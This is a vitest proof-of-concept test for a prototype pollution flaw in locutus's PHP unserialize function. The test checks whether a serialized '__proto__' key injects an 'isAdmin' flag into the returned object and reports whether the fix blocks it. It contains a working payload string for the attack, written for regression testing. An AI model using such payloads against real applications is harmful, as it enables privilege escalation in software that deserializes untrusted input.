// PoC for CVE-2026-33993 (CWE-1321): locutus php/var/unserialize assigns
// deserialized keys to a plain object via bracket notation without filtering
// __proto__, so a serialized "__proto__" key invokes the JS __proto__ setter
// and replaces the returned object's prototype with attacker content. Advisory
// repro verbatim. Base: config.isAdmin resolves true through the polluted
// prototype (and is hidden from Object.keys/hasOwnProperty) -> SUCCEEDED.
// Fix routes dangerous keys through Object.defineProperty as plain own props,
// so config.isAdmin is undefined -> BLOCKED.
import { describe, expect, it } from 'vitest'
import { unserialize } from '../../src/php/var/unserialize.ts'

describe('unserialize __proto__ prototype pollution PoC', () => {
  it('reports whether __proto__ injection pollutes the returned object prototype', () => {
    const payload = 'a:2:{s:9:"__proto__";a:1:{s:7:"isAdmin";b:1;}s:4:"name";s:3:"bob";}'
    const config = unserialize(payload) as Record<string, unknown>

    const injected = config && (config as any).isAdmin === true
    const hiddenFromOwn =
      config && typeof (config as any).hasOwnProperty === 'function'
        ? !Object.prototype.hasOwnProperty.call(config, 'isAdmin')
        : true

    console.log('isAdmin=', (config as any)?.isAdmin,
      'ownKeys=', JSON.stringify(Object.keys(config || {})),
      'hiddenFromOwn=', hiddenFromOwn)

    if (injected) {
      // Prototype was replaced: isAdmin is reachable but not an own property.
      console.log('POC_EXPLOIT_SUCCEEDED')
    } else {
      console.log('POC_BLOCKED')
    }
    expect(true).toBe(true)
  })
})
